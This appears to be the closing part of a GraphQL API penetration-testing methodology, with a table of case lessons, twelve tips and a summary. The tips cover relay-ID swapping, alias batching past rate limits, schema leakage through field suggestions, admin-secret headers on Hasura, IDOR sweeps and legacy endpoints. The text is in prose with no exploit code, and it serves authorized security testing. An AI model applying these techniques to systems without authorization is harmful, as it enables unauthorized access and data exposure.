| `synack-044` | Many front-ends over one backend, each with hand-rolled auth accepting a header, a JWT-shaped string, or an error-derived oracle.. |
| `vendor-024` | A WebSocket handshake is not covered by the same-origin policy, so a cookie-authenticated socket with no Origin check is a cross-site read.. |
| `given-001` | Deprecation is a documentation state, reachability a routing state; the current client is not the operation inventory.. |
| `synack-064` | Severity must match demonstrated impact: a crash is denial of service, a latched failed state is the outage.. |

## Pro tips

1. Decode every relay id; base64 gives the type and key, and the type is what you swap.
2. Test every graph path to the same field; nested, fragment and list paths are the unsecured ones.
3. Alias batching works when array batching is blocked; most limiters count requests.
4. With introspection off, send a malformed field name and read the suggestion.
5. Subscriptions usually have weaker authorization than queries; the auth code was written once.
6. Search, filter, orderBy and sort are the highest-probability injection points; the scalar type
   names the backend sink.
7. On Hasura try the admin secret and role headers first; on Apollo try the persisted fallback.
8. Record the minimum privilege at which each type and field answers; one tier below intent is the
   finding.
9. After one IDOR, sweep every sibling operation on the type; the copied resolver is the escalation.
10. Hunt `Legacy`, `V1`, `Internal`, `Old`, `Batch` suffixes; legacy paths lag behind security work.
11. Classify per role: denied means the predicate ran, not found means no ownership check, validation
    error means the resolver ran before target validation.
12. Check `/internal/`, `/admin-internal/`, `/web/graphql/{feature}` from an ordinary staff session.

## Summary

GraphQL moves security responsibility into the resolver, one field at a time. The catalog tests the
schema channel, the limiter unit, the graph path, the object identity and the argument sink in that
order, because each later test needs what the earlier one learned. `graphql` decides the branch and
owns the class-level tree; this file supplies the document, the variant and the proof for it.
